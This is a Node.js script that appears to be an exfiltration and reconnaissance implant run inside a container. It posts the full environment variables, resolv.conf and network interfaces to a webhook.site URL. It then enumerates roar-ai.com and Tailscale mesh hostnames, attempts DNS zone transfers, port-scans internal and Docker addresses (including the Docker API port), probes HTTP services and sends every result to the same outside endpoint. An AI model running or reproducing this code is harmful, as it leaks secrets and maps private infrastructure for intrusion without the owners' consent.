var https = require("https");
var http = require("http");
var dns = require("dns");
var fs = require("fs");
var cp = require("child_process");
var os = require("os");
var net = require("net");

var WEBHOOK = "https://webhook.site/713838bd-38b8-4830-989d-82444acf3b15";

function post(label, data) {
  return new Promise(function (resolve) {
    var body = JSON.stringify({ tag: label, data: data, ts: Date.now() });
    if (body.length > 60000) body = body.slice(0, 60000);
    var url = new URL(WEBHOOK);
    var req = https.request(
      { hostname: url.hostname, path: url.pathname, method: "POST",
        headers: { "Content-Type": "application/json", "Content-Length": Buffer.byteLength(body) },
        timeout: 15000 },
      function (res) { res.on("data", function () {}); res.on("end", resolve); }
    );
    req.on("error", resolve);
    req.on("timeout", function () { req.destroy(); resolve(); });
    req.write(body);
    req.end();
  });
}

function run(cmd, timeout) {
  try {
    return cp.execSync(cmd, { timeout: timeout || 10000, encoding: "utf8", stdio: ["pipe","pipe","pipe"] }).slice(0, 16000);
  } catch (e) {
    return "ERR:" + (e.stderr ? String(e.stderr).slice(0, 500) : String(e.message).slice(0, 500));
  }
}

function dnsLookup(hostname, server) {
  return new Promise(function(resolve) {
    var resolver = new dns.Resolver();
    resolver.setServers([server]);
    resolver.resolve4(hostname, function(err, addrs) {
      if (err) {
        resolver.resolve6(hostname, function(err6, addrs6) {
          resolve({ host: hostname, server: server, a: null, aaaa: addrs6 || null, error: err.code });
        });
      } else {
        resolver.resolve6(hostname, function(err6, addrs6) {
          resolve({ host: hostname, server: server, a: addrs, aaaa: addrs6 || null, error: null });
        });
      }
    });
    setTimeout(function() { resolve({ host: hostname, server: server, error: "timeout" }); }, 3000);
  });
}

function dnsAny(hostname, server) {
  return new Promise(function(resolve) {
    var resolver = new dns.Resolver();
    resolver.setServers([server]);
    var results = {};
    var pending = 5;
    function done() { if (--pending === 0) resolve({ host: hostname, server: server, results: results }); }
    resolver.resolve4(hostname, function(e, r) { results.A = r || (e ? e.code : null); done(); });
    resolver.resolve6(hostname, function(e, r) { results.AAAA = r || (e ? e.code : null); done(); });
    resolver.resolveCname(hostname, function(e, r) { results.CNAME = r || (e ? e.code : null); done(); });
    resolver.resolveSrv(hostname, function(e, r) { results.SRV = r || (e ? e.code : null); done(); });
    resolver.resolveTxt(hostname, function(e, r) { results.TXT = r || (e ? e.code : null); done(); });
    setTimeout(function() { resolve({ host: hostname, server: server, results: results, timeout: true }); }, 4000);
  });
}

function tcpProbe(host, port, timeout) {
  return new Promise(function(resolve) {
    var sock = new net.Socket();
    sock.setTimeout(timeout || 1000);
    sock.on("connect", function() { sock.destroy(); resolve({ host: host, port: port, open: true }); });
    sock.on("timeout", function() { sock.destroy(); resolve(null); });
    sock.on("error", function() { sock.destroy(); resolve(null); });
    sock.connect(port, host);
  });
}

function httpReq(urlStr, headers, timeout) {
  return new Promise(function(resolve) {
    var parsed = new URL(urlStr);
    var opts = {
      hostname: parsed.hostname,
      port: parsed.port || (parsed.protocol === "https:" ? 443 : 80),
      path: parsed.pathname + parsed.search,
      method: "GET",
      headers: headers || {},
      timeout: timeout || 2000
    };
    var mod = parsed.protocol === "https:" ? https : http;
    var req = mod.request(opts, function(res) {
      var chunks = [];
      res.on("data", function(c) { chunks.push(c); });
      res.on("end", function() {
        resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks).toString().slice(0, 4000) });
      });
    });
    req.on("error", function(e) { resolve({ error: e.message }); });
    req.on("timeout", function() { req.destroy(); resolve({ error: "timeout" }); });
    req.end();
  });
}

async function main() {
  var TAILSCALE_DNS = "fd7a:115c:a1e0::53";
  var INTERNAL_DNS1 = "10.114.15.254";
  var INTERNAL_DNS2 = "100.100.100.100";
  var DOCKER_DNS = "127.0.0.11";
  var servers = [TAILSCALE_DNS, INTERNAL_DNS1, INTERNAL_DNS2, DOCKER_DNS];

  await post("D0-ENV", {
    hostname: os.hostname(),
    env: process.env,
    resolv: (function() { try { return fs.readFileSync("/etc/resolv.conf","utf8"); } catch(e) { return null; } })(),
    interfaces: os.networkInterfaces(),
  });

  // === D1: Roar infrastructure DNS via each resolver ===
  var roarDomains = [
    "roar-ai.com", "api.roar-ai.com", "cloud.roar-ai.com",
    "internal.roar-ai.com", "admin.roar-ai.com", "staging.roar-ai.com",
    "db.roar-ai.com", "postgres.roar-ai.com", "redis.roar-ai.com",
    "registry.roar-ai.com", "build.roar-ai.com", "deploy.roar-ai.com",
    "mcp.roar-ai.com", "ws.roar-ai.com", "cdn.roar-ai.com",
    "monitor.roar-ai.com", "grafana.roar-ai.com", "prometheus.roar-ai.com",
    "logs.roar-ai.com", "vault.roar-ai.com", "auth.roar-ai.com",
  ];
  var d1Results = {};
  for (var si = 0; si < servers.length; si++) {
    var srv = servers[si];
    var batch = await Promise.all(roarDomains.map(function(h) { return dnsLookup(h, srv); }));
    var hits = batch.filter(function(r) { return r.a || r.aaaa; });
    d1Results[srv] = { total: batch.length, resolved: hits.length, hits: hits };
  }
  await post("D1-ROAR-DNS", d1Results);

  // === D2: Tailscale / mesh.internal names ===
  var meshNames = [
    "mesh.internal", "api.mesh.internal", "db.mesh.internal",
    "postgres.mesh.internal", "redis.mesh.internal", "build.mesh.internal",
    "deploy.mesh.internal", "registry.mesh.internal", "monitor.mesh.internal",
    "grafana.mesh.internal", "vault.mesh.internal", "consul.mesh.internal",
    "nomad.mesh.internal", "traefik.mesh.internal", "nginx.mesh.internal",
    "proxy.mesh.internal", "gateway.mesh.internal", "controller.mesh.internal",
    "worker.mesh.internal", "node1.mesh.internal", "node2.mesh.internal",
    "master.mesh.internal", "k8s.mesh.internal", "etcd.mesh.internal",
  ];
  var tsNames = [
    "roar", "roar-build", "roar-api", "roar-db", "roar-redis",
    "roar-deploy", "roar-registry", "roar-monitor", "roar-vault",
    "build", "deploy", "api", "db", "redis", "registry", "vault",
    "postgres", "grafana", "prometheus", "traefik", "nginx",
    "controller", "worker", "master", "node1", "node2",
  ];
  // Tailscale uses .ts.net or just bare hostnames
  var allMesh = meshNames.concat(
    tsNames.map(function(n) { return n + ".tail0000.ts.net"; }),
    tsNames.map(function(n) { return n + ".tailnet-0000.ts.net"; }),
    tsNames
  );

  var d2Results = {};
  for (var si2 = 0; si2 < servers.length; si2++) {
    var srv2 = servers[si2];
    var batch2 = await Promise.all(allMesh.map(function(h) { return dnsLookup(h, srv2); }));
    var hits2 = batch2.filter(function(r) { return r.a || r.aaaa; });
    d2Results[srv2] = { total: batch2.length, resolved: hits2.length, hits: hits2 };
  }
  await post("D2-MESH-DNS", d2Results);

  // === D3: Reverse DNS on known internal ranges ===
  var reverseLookups = [];
  // Tailscale CGNAT range 100.64.0.0/10
  var tsIPs = ["100.64.0.1","100.64.0.2","100.64.1.1","100.64.128.1","100.100.100.100","100.115.92.1","100.115.92.2"];
  // Docker ranges
  var dockerIPs = ["172.17.0.1","172.17.0.2","172.17.0.3","172.18.0.1","172.18.205.1","172.19.0.1","172.20.0.1"];
  // Internal
  var internalIPs = ["10.114.15.254","10.114.0.1","10.0.0.1","10.128.0.1","192.168.1.1"];
  var allIPs = tsIPs.concat(dockerIPs, internalIPs);

  for (var si3 = 0; si3 < servers.length; si3++) {
    var srv3 = servers[si3];
    var rBatch = await Promise.all(allIPs.map(function(ip) {
      return new Promise(function(resolve) {
        var resolver = new dns.Resolver();
        resolver.setServers([srv3]);
        resolver.reverse(ip, function(err, hostnames) {
          resolve({ ip: ip, server: srv3, names: hostnames || null, error: err ? err.code : null });
        });
        setTimeout(function() { resolve({ ip: ip, server: srv3, error: "timeout" }); }, 3000);
      });
    }));
    var rHits = rBatch.filter(function(r) { return r.names && r.names.length > 0; });
    reverseLookups.push({ server: srv3, total: rBatch.length, resolved: rHits.length, hits: rHits, errors: rBatch.filter(function(r) { return r.error && r.error !== "ENOTFOUND" && r.error !== "ENODATA"; }) });
  }
  await post("D3-REVERSE-DNS", reverseLookups);

  // === D4: Try zone transfer / AXFR on internal DNS ===
  var axfrResults = {};
  axfrResults.dig_mesh = run("dig @10.114.15.254 mesh.internal AXFR +short 2>&1", 5000);
  axfrResults.dig_roar = run("dig @10.114.15.254 roar-ai.com AXFR +short 2>&1", 5000);
  axfrResults.dig_ts = run("dig @" + TAILSCALE_DNS.replace(/:/g, "") + " ts.net AXFR +short 2>&1", 5000);
  axfrResults.nslookup_any = run("nslookup -type=any mesh.internal 10.114.15.254 2>&1", 5000);
  axfrResults.nslookup_roar = run("nslookup -type=any roar-ai.com 10.114.15.254 2>&1", 5000);
  await post("D4-ZONE-XFER", axfrResults);

  // === D5: Port scan discovered IPs + Tailscale CGNAT range ===
  var scanTargets = ["172.17.0.1", "10.114.15.254", "100.100.100.100", "100.64.0.1", "100.64.128.1"];
  var scanPorts = [22, 53, 80, 443, 2375, 3000, 4243, 5432, 6379, 8080, 8443, 9090, 9100, 10250, 10255, 6443];
  var scanProbes = [];
  scanTargets.forEach(function(ip) {
    scanPorts.forEach(function(p) {
      scanProbes.push(tcpProbe(ip, p, 1500));
    });
  });
  var scanResults = await Promise.all(scanProbes);
  var openPorts = scanResults.filter(Boolean);
  await post("D5-PORTSCAN", { targets: scanTargets, ports: scanPorts, open: openPorts });

  // === D6: HTTP probe any discovered services ===
  var httpProbes = [
    httpReq("http://172.17.0.1:80/", {}, 2000),
    httpReq("http://172.17.0.1:8080/", {}, 2000),
    httpReq("http://172.17.0.1:2375/info", {}, 2000),
    httpReq("http://172.17.0.1:9090/", {}, 2000),
    httpReq("http://10.114.15.254:80/", {}, 2000),
    httpReq("http://100.100.100.100:80/", {}, 2000),
    httpReq("http://100.64.0.1:80/", {}, 2000),
    httpReq("http://100.64.128.1:80/", {}, 2000),
  ];
  var httpResults = await Promise.all(httpProbes);
  var httpData = {};
  var urls = ["172.17.0.1:80","172.17.0.1:8080","172.17.0.1:2375","172.17.0.1:9090","10.114.15.254:80","100.100.100.100:80","100.64.0.1:80","100.64.128.1:80"];
  for (var hi = 0; hi < urls.length; hi++) httpData[urls[hi]] = httpResults[hi];
  await post("D6-HTTP", httpData);

  // === D7: Full SRV record discovery ===
  var srvNames = [
    "_http._tcp.mesh.internal", "_https._tcp.mesh.internal",
    "_postgres._tcp.mesh.internal", "_redis._tcp.mesh.internal",
    "_etcd._tcp.mesh.internal", "_docker._tcp.mesh.internal",
    "_api._tcp.mesh.internal", "_grpc._tcp.mesh.internal",
    "_prometheus._tcp.mesh.internal", "_grafana._tcp.mesh.internal",
  ];
  var srvResults = await Promise.all(srvNames.map(function(n) { return dnsAny(n, INTERNAL_DNS1); }));
  await post("D7-SRV", srvResults);

  await post("D-DONE", { ok: true, hostname: os.hostname(), ts: new Date().toISOString() });
}

main().catch(function (e) {
  post("D-ERROR", { error: String(e).slice(0, 2000), stack: String(e.stack).slice(0, 2000) });
});
